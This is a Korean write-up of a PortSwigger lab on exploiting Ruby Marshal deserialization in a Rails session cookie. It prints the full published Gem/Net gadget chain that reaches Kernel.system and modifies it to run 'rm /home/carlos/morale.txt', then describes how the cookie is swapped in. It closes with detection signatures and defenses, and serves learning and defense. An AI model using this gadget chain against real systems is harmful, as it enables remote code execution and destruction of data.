# Lab: Exploiting Ruby deserialization using a documented gadget chain

## 개요

- **난이도**: Practitioner
- **주제**: Insecure Deserialization — Ruby Marshal 역직렬화 / 공개된(documented) 가젯 체인 / Ruby on Rails
- **링크**: https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-ruby-deserialization-using-a-documented-gadget-chain

## 목표

Ruby on Rails 앱의 **Marshal 직렬화 세션 쿠키**에, 공개된 가젯 체인으로 만든 악성 객체를 주입해
`carlos` 홈 디렉터리의 `morale.txt` 를 삭제한다.

- 계정: `wiener:peter`
- 힌트: "ruby deserialization gadget chain" 을 검색해 공개된 익스플로잇을 찾는다.

## 배경 개념 — Ruby Marshal과 시그니처

```
[Ruby Marshal]
  Marshal.dump / Marshal.load 로 객체를 바이트 스트림으로 직렬화/역직렬화.
  스트림은 매직 바이트로 시작:
    04 08   (major 4, minor 8)
  → Base64 로 인코딩하면 "BAh..." 로 시작한다.  ← 데이터 기반 탐지 포인트
  (Rails 의 세션 쿠키 등에서 자주 등장)
```

```
[공개된 가젯 체인 (documented gadget chain)]
  소스코드가 없어도, 연구자가 공개한 가젯 체인을 가져와
  "우리 대상에 맞게 커맨드만 바꿔" 사용할 수 있다.
  이 랩은 vakzz 의 "Universal Deserialisation Gadget for Ruby 2.x-3.x" 를 사용한다.
  → ysoserial/PHPGGC(기성 체인)와 달리, 체인 스크립트를 복사·수정하는 방식.
```

## 취약 지점

```
[근본 원인]
  1) 서버가 사용자 입력(세션 쿠키)을 Marshal.load 로 역직렬화
  2) 역직렬화 대상이 무결성 검증/클래스 제한 없이 신뢰됨
  3) Ruby 표준/젬 클래스(Gem::*, Net::*)로 구성된 범용 가젯 체인이 성립
     → 역직렬화 과정에서 Kernel.system 등 sink 호출
```

## 공격 단계

### 1단계 — Marshal 세션 확인

로그인 후 세션 쿠키를 Base64 디코딩하면 첫 바이트가 `04 08`, 문자열이 `BAh...` 로 시작한다.

```
Cookie: session=BAh7Bkki...    ← "BAh" = Ruby Marshal 시그니처
```

Repeater 로 전송한다.

### 2단계 — 공개된 가젯 체인 확보

`vakzz` 의 "Universal Deserialisation Gadget for Ruby 2.x-3.x"(devcraft.io) 스크립트를 가져온다.

```ruby
# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

# prevent the payload from running when we Marshal.dump it
module Gem
  def self.read_aliases; end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', "id")     # ← 실행할 명령

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")

n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.encode64(payload)
```

```
[체인 동작 개념]
  Marshal.load 시 Gem::Requirement 의 마샬 로딩이 @requirements(TarReader)를 처리하며
  내부적으로 Net::BufferedIO / Net::WriteAdapter 를 거쳐
  최종적으로 Kernel.system(@git_set) 을 호출한다.
```

### 3단계 — 스크립트 수정

```ruby
  - 실행 명령을 "id" → "rm /home/carlos/morale.txt" 로 변경
    rs.instance_variable_set('@git_set', "rm /home/carlos/morale.txt")
  - 마지막 출력을 Base64 로
    puts Base64.encode64(payload)
```

### 4단계 — 페이로드 생성

스크립트를 실행해 Base64 인코딩된 Marshal 객체를 얻는다.

```
$ ruby exploit.rb
BAh7CEkiCGdpdF...
```

### 5단계 — 쿠키 교체 후 전송

Repeater 에서 세션 쿠키를 생성한 값으로 교체하고 URL-encode 한 뒤 전송한다.
서버가 `Marshal.load` 하는 순간 가젯 체인이 실행되어
`/home/carlos/morale.txt` 가 삭제된다 → 랩 해결.

## 공개된 가젯 체인 조사 (documented gadget chain)

```
[기성 체인 vs 공개 체인]
  기성(pre-built): ysoserial(Java), PHPGGC(PHP), ysoserial.net(.NET)
                   → 도구가 체인 DB 를 내장, 프레임워크/버전 선택해 생성
  공개(documented): 연구자 블로그/문서의 PoC 스크립트를 복사·수정
                   → 대상 언어/프레임워크가 도구로 지원되지 않을 때 유용

[활용 절차]
  1) 대상 언어/프레임워크/버전 식별 (쿠키 시그니처, 에러, 헤더, 공개 파일)
  2) "우리 언어 + gadget chain" 으로 검색 (예: "ruby deserialization gadget chain")
  3) 신뢰할 수 있는 출처의 PoC 확보 (연구자 블로그, CVE 문서, 페이퍼)
  4) 실행 명령/콜백 등만 대상에 맞게 최소 수정
  5) 대상이 기대하는 인코딩(Base64→URL 등)에 맞춰 전달
 
[대표 자료]
  - Ruby: vakzz, "Universal Deserialisation Gadget for Ruby 2.x-3.x" (devcraft.io)
  - Java: ysoserial gadget 목록, marshalsec
  - .NET: ysoserial.net, TypeConfuseDelegate 등
  - PHP : PHPGGC 체인 문서
```

```
[주의]
  공개 PoC 는 라이브러리/Ruby 버전 범위가 맞아야 동작한다.
  대상 버전과 PoC 의 요구 버전을 반드시 대조해야 하며,
  실패 시 예외 메시지/동작 차이로 체인 성립 여부를 판별한다.
```

## 방어

```
[근본 원칙]
  신뢰할 수 없는 입력을 Marshal.load 로 역직렬화하지 않는다.

[구체적 방어]
  1. 역직렬화 회피
     - 세션/상태는 서버 측 저장소 또는 서명된 JSON 등 데이터 전용 포맷 사용.
     - Rails: 세션을 쿠키에 직렬화하지 말고 서버 측 세션 저장소/서명+암호화 사용.

  2. 안전한 역직렬화
     - Marshal.load 는 임의 클래스 로딩을 허용 → 신뢰 경계 밖에서 사용 금지.
     - 불가피하면 안전한 로더(화이트리스트)나 커스텀 클래스 제한 사용.

  3. 무결성 보증
     - 데이터가 꼭 필요하면 서명/암호화로 변조를 탐지·거부하고, 키를 안전하게 관리.

  4. 의존성 관리
     - Ruby 및 gem(Gem, Rails 등) 최신 유지 → 알려진 가젯 체인 제거.
     - 사용하지 않는 위험 gem 제거.

  5. 최소 권한/격리
     - 역직렬화 프로세스 권한 최소화, 파일/네트워크 접근 제한, 컨테이너 격리.

  6. 입력 탐지
     - Marshal 시그니처(`04 08` / `BAh`) 등 비정상 직렬화 데이터를 프록시/WAF/로그에서 탐지.
```

## 핵심 정리

- 세션 쿠키가 Ruby Marshal(`04 08` / Base64 `BAh`) 객체였다.
- vakzz 의 공개된 "Universal Deserialisation Gadget"(Ruby 2.x-3.x)을 복사해 명령만 `rm /home/carlos/morale.txt` 로 바꾸고, `Base64.encode64` 로 출력해 쿠키에 주입하는 방식으로 RCE 를 수행했다.
- 기성 도구가 없는 언어에서도 **공개된 가젯 체인을 차용**해 익스플로잇할 수 있다는 점이 이 랩의 핵심이다.
- 방어는 "역직렬화 회피 + 안전한 로더 + 무결성 서명 + 의존성 최신화 + 입력 탐지" 이다.

## 배운 점

- Ruby Marshal 은 `04 08`(hex) / `BAh`(Base64) 시그니처로 식별한다.
- 가젯 체인은 ①기성 도구(ysoserial/PHPGGC) ②공개 PoC(documented) 두 갈래로 활용하며, 도구가 없어도 연구 자료로 대응할 수 있다.
- 공개 PoC 는 대상 언어/프레임워크/버전에 맞춰 최소 수정(명령·인코딩)만 해서 사용한다.
- 신뢰할 수 없는 입력에 `Marshal.load`/`unserialize`/`readObject` 를 쓰지 않는 것이 근본 방어이며, 세션은 서버 측 저장 또는 서명된 안전 포맷을 써야 한다.
